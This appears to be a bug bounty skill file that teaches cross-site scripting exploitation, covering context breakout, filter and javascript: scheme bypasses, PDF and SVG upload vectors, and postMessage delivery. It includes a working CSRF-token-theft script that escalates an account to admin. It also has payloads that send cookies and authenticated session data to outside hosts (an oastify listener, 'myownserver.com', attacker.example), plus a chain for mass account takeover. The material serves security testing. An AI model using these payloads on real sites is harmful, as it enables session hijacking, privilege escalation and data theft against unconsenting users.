---
name: bb-xss
description: "XSS: reflected, stored, DOM and mutation XSS, context breakout, CSP bypass."
---

# XSS — Bug Bounty Skill

## Overview

Cross-Site Scripting is the execution of attacker-controlled script in a victim's browser, in the
origin of the vulnerable application. The browser cannot tell your script from the application's, so
the script runs with the victim's session, reads what the page can read, and calls what the page can
call.

Three delivery shapes:

- **Reflected** — the payload is in the request and comes back in the response. Needs a crafted link,
  so it needs the victim to click.
- **Stored (persistent)** — the payload is saved server-side and served to whoever views the affected
  content. No interaction beyond viewing, which is why it is worth more.
- **DOM-based** — the payload never reaches the server; a client-side source flows into a dangerous
  sink. The server logs and WAF never see it.

### The two reframings that matter more than the payload

**1. `HttpOnly` does not end the chain.** Finding `document.cookie` blocked by an `HttpOnly` session
cookie is where most hunters stop. Do not. You do not need the session cookie if the script can act
*as* the victim:

- **Read a CSRF token and use it.** Fetch the page holding the token, parse it out of the DOM, then
  make the state-changing request with it. Because the request originates from the same origin, the
  origin check passes and the token is accepted.
- **Call an API the victim is authorised for.** A verified case bypassed `HttpOnly` entirely by using
  the XSS to call the admin password-reset and email-change APIs — the browser supplies the session
  automatically, so the script never needs to read it.
- **Ask the page's own SDK for a token.** A verified chain: the rewards page's JavaScript could simply
  request the account token, and since the XSS *was* the page JS, it inherited that capability.
- **Steal a non-`HttpOnly` token** — a JWT in `localStorage`, a CSRF token, an API key in a global.

**2. The sink is the vulnerability, not the reflection.** Reflection tells you input reaches output.
The bug is that output reaching an executable sink. Before writing a payload, identify the context
(HTML text, attribute, JS string, URL, CSS) and the sink (`innerHTML`, `document.write`, `eval`,
`location`, a framework's raw-HTML escape hatch). Payload shape follows from that, not from a list.

Where sinks hide, worth checking first:

- `element.innerHTML = <server data>` — a confirmed pattern: a profile field was not HTML-encoded (only
  JSON-transport encoded), the SDK assigned it to `w.html`, and the banner was rendered with
  `element.innerHTML`. The payload fired on the rewards origin.
- A concatenated HTML template built from user data and rendered raw.
- File preview and viewer features — PDF and SVG viewers render active content.
- Error, redirect and callback pages that reflect a parameter.
- Legacy libraries loaded from a CDN (jQuery 1.7.2 carries known XSS CVEs) and third-party widgets.

## Techniques & Methodology

### 1. Classify the context before choosing a payload

**First, find the reflection with a canary.** Before crafting a context-specific payload, confirm your
input comes back at all — and *where*. Put a unique marker in every parameter and grep the response:

```bash
curl -sk "https://target.tld/search?q=XSSCANARY" | grep -i "XSSCANARY"
curl -sk "https://target.tld/page?utm_source=XSSCANARY" | grep -i "XSSCANARY"
```

The `utm_*` and tracking parameters are worth including explicitly — they are the ones developers forget
to escape, because they assume analytics values never reach a rendered sink. A hit tells you the value
is reflected; *where* it appears tells you the context. Use a distinctive string, not `test`.

| Context | Payload shape |
|---|---|
| HTML text | `<svg onload=alert(1)>`, `<img src=x onerror=alert(1)>` |
| Inside a quoted attribute | `"><img src=x onerror=alert(1)>` |
| Inside an unquoted attribute | `x onmouseover=alert(1) ` or `onx=() onerror=alert(1)` |
| Inside a `<script>` string | `';alert(1)//` or `</script><script>alert(1)</script>` |
| Inside a URL attribute | `javascript:alert(1)` (sink permitting) |
| Inside CSS | `</style><script>alert(1)</script>` |
| JSON response consumed by a renderer | depends on the client sink, not the JSON escaping |

The attribute context is the one most often mis-read. A verified payload set for three fields returned
inside an attribute used a duplicated-handler trick:

```
<img src=x onx=() onerror=alert('title')>
<img src=x onx=() onerror=alert('description')>
<img src=x onerror=alert('requirements')>
```

### 2. Find the sink, then walk back to a source

For DOM XSS, read the JS bundle and trace. Sources: `location`, `location.hash`, `location.search`,
`document.URL`, `document.referrer`, `window.name`, `postMessage`, `localStorage`. Sinks:
`innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `setTimeout(<string>)`,
`Function`, `location.assign/replace/href`, `jQuery.html()/$()`.

A verified DOM-XSS discovery path: reading bundles specifically for anything consuming a URL parameter
and passing it to `location.assign` / `location.replace` / `location.href` — the error-page component
was the sink.

**Prototype-traversal sinks.** A client-side sink that copies an attacker-supplied object into a script
context can be reached through `constructor` rather than a literal payload — the same primitive as
server-side prototype pollution, with a DOM gadget instead. These shapes reach `Function` without
appearing to call it:

```
toString().constructor.prototype.charAt%3d[].join;[1]
orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1
```

The `constructor` chain is worth grepping for in the bundle alongside the ordinary sinks, because a sink
that appears to receive data can be turned into code when the data is an object whose property is read
through the prototype.

### 3. Defeat filtering by changing the shape, not the intent

Filters usually match case-sensitively, or on a specific token:

- **Case**: `<Script>alert(1)</script>` bypassed a filter that only blocked the lowercase form. A
  verified case: `<script>alert(1)</script>` reflected as plain text, while `<Script>alert(1)` was
  injected into the DOM.
- **Nesting and re-entry**: `"><img src=x onerror="...">` where the payload reopens an attribute and
  injects an event handler.
- **Alternate tags**: `svg`, `img`, `details`, `marquee`, `video`, `audio`, `iframe`, `body`,
  `input autofocus`.
- **Encoding**: HTML entities, URL encoding, double encoding, Unicode escapes — test each layer the
  input traverses.
- **Break out of a JSON envelope**: a value that is JSON-escaped but not HTML-escaped becomes real
  markup once the client's SDK parses it.

Also probe whether *any* special character is rejected. If `<`, `>`, `/`, `\`, `*`, `{`, `}`, `#` all
trigger "special characters are not allowed", validation exists — and the question becomes which
character it misses.

**Breaking out of a closed context (`<select>`, `<textarea>`, `<title>`).** Some sinks place your input
inside an element that restricts what can appear on the page. A `<select>` is the common case — you
cannot open an arbitrary tag inside it, but you can close it and start your own:

```html
">
</select><img src=1 onerror=alert(1)>
```

The `">` closes the attribute the application opened, then `</select>` ends the restricted context so a
script-capable element can follow. Test the closed-context tags (`select`, `textarea`, `title`,
`noscript`, `template`) individually, because the breakout is what makes a payload work there rather
than the payload itself.

**Focus-based execution when event handlers are filtered.** When `onerror`/`onload` are blocked, a
`tabindex` plus a focus trigger reaches a focus handler instead:

```html
<form id=x tabindex=0 onfocus=print()><input id=attributes>
```

Also useful: `<input autofocus onfocus=...>`, `<details open ontoggle=...>`, and `onchange` on a form
control the page will interact with.

### 4. Uploads are an XSS surface

A verified pair of findings on one platform: resumes uploaded as **PDF** and avatars uploaded as
**SVG**, both stored and retrievable by direct link with no content validation.

- **PDF**: generate a PDF containing JavaScript with a small helper and upload it. When a team member
  opened the PDF in the app's viewer, the payload executed in their session.
  ```
  python generate_pdf_xss.py "alert(document.cookie)"
  ```
  Then upload, and confirm the alert fires inside the application's viewer — that confirmation is the
  difference between a theoretical and a proven finding.
- **SVG**: an SVG is XML and executes script natively when rendered in a browser context.
  ```html
  <svg xmlns="http://www.w3.org/2000/svg">
    <script>alert('Hello from SVG script');</script>
  </svg>
  ```
  Test whether the SVG is served with an image content-type (safe) or rendered inline / navigated to
  directly (executes).

Test the *viewer*, not just the upload: an image upload point that filters payloads may sit next to a
separate document endpoint that does not.

### 5. Chain XSS into privilege escalation

The highest-value XSS escalates the attacker's own role rather than stealing anything. The recipe from
a verified stored-XSS-to-organization-admin escalation:

1. **Find the XSS** in a feature that persists (a contact note; "no filtering and a weak CSP enabled",
   `"><img src/onerror=alert(0)>` fired immediately).
2. **Accept that `HttpOnly` blocks the session cookie** and choose a different objective.
3. **Target the privilege-granting endpoint** — in this case, a feature letting an Organization Admin
   promote any user to Organization Admin.
4. **Read the CSRF token from the admin's own page**, then issue the promoting `PUT` from within the
   XSS context. Origin validation is satisfied because the request comes from the same host.
5. **Wait for the privileged user to open the poisoned content.**

The exfiltration-plus-token-theft variant, where the XSS reads a CSRF token out of the victim's page
and performs a privileged request:

```html
"><img src=x onerror="
(async function() {
  try {
    const csrfPageResponse = await fetch('https://[redacted].com/agents/[admin_numeric_id]', { credentials: 'include' });
    const csrfPageText = await csrfPageResponse.text();
    const parser = new DOMParser();
    const doc = parser.parseFromString(csrfPageText, 'text/html');
    const csrfToken = doc.querySelector('meta[name=\'csrf-token\']').getAttribute('content');

    if (!csrfToken) { console.error('CSRF token not found'); return; }

    await fetch('https://[redacted].com/api/redacted/[attacker_numeric_id]/map_workspace_redacted', {
      method: 'PUT',
      credentials: 'include',
      headers: {
        'Content-Type': 'application/json',
        'X-Csrf-Token': csrfToken,
        'X-Requested-With': 'XMLHttpRequest'
      },
      body: JSON.stringify({
        'observer_of': [],
        'member_of': [],
        'roles': [{ 'role_id': [admin_role_numeric_id], 'assignment_scope': 'entire_helpdesk' }],
        'workspace_id': 1
      })
    });

    alert('Admin Escalation PoC Request Sent');
  } catch (err) { console.error('Error:', err); }
})();
">
```

### 6. Chain IDOR + stored XSS for mass account takeover

A verified chain that multiplies the impact: the `/api/jobs/{id}` endpoint failed to check ownership
(IDOR), and multiple fields in the update were stored-XSS sinks. Together:

```
1. Enumerate job IDs via available API endpoints
2. Use IDOR to overwrite job postings owned by other users
3. Inject a malicious XSS payload into multiple job entries
4. Wait for victims to view the job listings
5. When victims access the manipulated job details page, their session cookies are
   automatically exfiltrated, allowing the attacker to hijack their accounts.
```

The IDOR is what turns one victim into every victim; the XSS is what turns content modification into
session theft. Report the chain, not either half.

### 6b. Deliver through an iframe and `postMessage`

Where a sink lives in a page you cannot navigate the victim to directly, a frame plus a message reaches
it — and the payload never appears in the URL the victim clicks:

```html
<iframe src="TARGET_URL" onload="frames[0].postMessage('INJECTION','*')"></iframe>
```

The `onload` fires after the framed page has registered its message listener, so the injection is
delivered when the sink is ready. This is the delivery half of a `postMessage` sink; see
[cors_misconfig.md](cors_misconfig.md) for the handler-side analysis (the missing `origin` check that
makes the sink reachable in the first place).

### 7. Beat the `javascript:` scheme filter

When the sink is a client-side navigation and the scheme is filtered, an exhaustive set worth working
through — a verified enumeration where every variant was `403`:

```
javascript:alert(1)
javascript:alert%28%29                            # percent-encoded parens
javascript:%2528%2529                              # double-encoded
javascript:eval(name)
javascript:Function(name)()
javascript:setTimeout(name)
javascript:[].constructor.constructor(name)()
javascript:({}).valueOf.constructor(name)()
javascript:new Function(name)()
javascript:document.body.innerHTML=...
javascript:location='https://...'
java%E2%80%8Bscript:alert(1)                       # zero-width space
java%C0%80script:alert(1)                          # overlong UTF-8
```

When this whole set is blocked, the finding is still real if *any* sink accepts the scheme — test the
same payload in every context the parameter reaches, and look for a different sink in the same app
(an attribute context, a redirect target, a client-side `location` assignment) rather than fighting
the filter.

### 8. Look at static and unglamorous pages

A verified finding came from a **static site**, where a stored XSS was least expected:

> *"the page was on a static website, so no one would expect a stored XSS here. But the difference for
> me is that I scan websites manually — I open every page and check all the forms."*

Minor-looking forms (display name, profile note, support request, "leave feedback") are the highest-yield
stored-XSS surfaces because they persist and are viewed by staff.

## Payload / Script Library

Context probes:

```html
<script>alert(1)</script>
<Script>alert(1)</script>
<img src=x onerror=alert(1)>
<img src=x onx=() onerror=alert(1)>
"><img src=x onerror=alert(1)>
<svg onload=alert(1)>
<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>
<details open ontoggle=alert(1)>
<input autofocus onfocus=alert(1)>
javascript:alert(document.cookie)
```

Marked payloads that prove which field fired:

```
first_name = ZzZ<img src=x onerror=alert(1)>ZzZ
→ rendered as: Hey, ZzZ<img src=x onerror=alert(1)>ZzZ!
```

Exfiltration to an out-of-band listener:

```html
<img src=x onerror=this.src='http://XXXXXX.oastify.com/?c='+document.cookie>
```

```javascript
fetch("myownserver.com?cookies=" + document.cookies).then((r)=>r.json).then((r)=>console.log(r))
```

`HttpOnly` bypass — read an authenticated API instead of the cookie:

```html
<script>
    fetch('/api/auth/session', {
        method: 'GET',
        credentials: 'include'      // the browser attaches the session for us
    })
    .then(response => response.text())
    .then(data => {
        fetch('https://attacker.example/beeceptor?data=' + encodeURIComponent(data), { method: 'GET' });
    })
    .catch(error => console.error('Error:', error));
</script>
```

PDF-based stored XSS:

```bash
python generate_pdf_xss.py "alert(document.cookie)"
# then upload the generated PDF and open it in the application's viewer
```

SVG-based stored XSS:

```html
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert('Hello from SVG script');</script>
</svg>
```

Legacy-library and untrusted-CDN vectors to check for:

```html
<script src="https://cdn.example.com/jquery-1.7.2.min.js"></script>
<script src="https://cdn.example.com/lib.js"></script> <!-- no integrity attribute -->
```

## Tools

- **Burp Suite** — Repeater for context probes; Intruder to fuzz a payload list against one parameter;
  the scanner catches easy reflected cases and misses context-specific and DOM ones.
- **Browser DevTools** — the only way to confirm a DOM-XSS source-to-sink flow and to see whether a
  payload was HTML-encoded or merely JSON-escaped. The console shows *why* a payload did not fire.
- **DOM Invader** (Burp) — traces sources to sinks automatically and finds DOM XSS that static payload
  testing misses.
- **An OOB listener** (collaborator / interactsh) — blind XSS and cookie exfiltration confirmation.
- **A PDF-with-JS generator** — for the document-viewer vector.
- **The JS bundle, read by hand** — the single highest-yield source for DOM sinks; grep for
  `innerHTML`, `document.write`, `eval`, `location.assign`.
- **XSS cheat sheets** — for payload shapes per context, not as a substitute for identifying the sink.

## Testing Checklist

- [ ] Identify every reflected parameter and its exact context (HTML, attribute, JS, URL, CSS).
- [ ] Identify every stored field that is later rendered to another user.
- [ ] Read the JS bundle for sources and sinks; trace DOM XSS by hand.
- [ ] Test alternate handlers, alternate tags, and case variation against any filter.
- [ ] Test each encoding layer the input traverses (single, double, Unicode).
- [ ] Test PDF and SVG upload plus the viewer that renders them.
- [ ] Test a static/unglamorous page's forms — display name, note, feedback.
- [ ] Check for legacy libraries and CDN scripts without SRI.
- [ ] Attempt the full `javascript:` variant set if the sink is a navigation.
- [ ] If `HttpOnly` blocks the cookie, pivot to CSRF-token theft or authenticated API calls.
- [ ] Attempt privilege escalation via a promoting/role-assigning endpoint.
- [ ] Check whether an IDOR lets you plant the stored payload on other users' content.
- [ ] Confirm execution in a real browser against a second account, not just a reflected string.

## Notes & Edge Cases

- **`HttpOnly` is not a dead end**, and treating it as one is the most common missed escalation. The
  script does not need the cookie; the browser attaches it. Read a CSRF token, call an API, or ask the
  page's SDK for a token.
- **Reflection is not execution.** Seeing `<` returned in the response proves nothing until you prove
  the browser *executes* it. A payload that is JSON-escaped but not HTML-escaped executes after the
  client parses it — and one that is HTML-escaped does not, regardless of how it looked in the raw
  response.
- **The response body is not the sink.** For DOM XSS, the server can return a perfectly safe response
  and the client can still execute it. Test in a browser.
- **A weak CSP is a hint, not a blocker.** A verified case had "no filtering and a weak CSP enabled" —
  a weak CSP is often bypassable via an allowed script host, a JSONP endpoint, or `unsafe-inline`.
  Read the policy before concluding.
- **An XSS considered low-privilege may be the escalation you need.** In a verified case the program
  did not fix the XSS because it was reported as low privilege, and the researcher used it to reach
  Organization Admin. Severity is often under-estimated at triage time.
- **Stored XSS on an unreleased or trigger-gated feature can be invisible to real victims.** A verified
  case had the poisoning payload sitting in `first_name`, loaded but not rendered, because production
  showed a different banner — until a trigger token caused the unreleased banner to render. Before
  claiming a working chain, confirm the sink actually renders for a normal user.
- **Self-XSS is not a finding.** If the payload only executes for the person who entered it, there is no
  victim. Chain it with CSRF, or find a field another user will view.
- **Input validation existing is not the same as it working.** Test which characters pass, not whether
  an error appears.
- **Check whether the app is a static site or an SPA before assuming the server is involved.** A
  static site can still have a stored XSS if it posts to a backend; an SPA may have its sink entirely
  client-side.
- **The exfiltration endpoint must not be blocked by CSP.** A `connect-src` restriction will silently
  kill your `fetch` while `alert` still works — a verified PoC used `alert` for the proof and had to
  check separately whether the exfil call succeeded.
- **Do not stop at cookie theft.** Password-reset, email-change, role-assignment and API-key-creation
  endpoints are all reachable from an XSS context with the victim's authority, and several are more
  damaging than a session cookie.
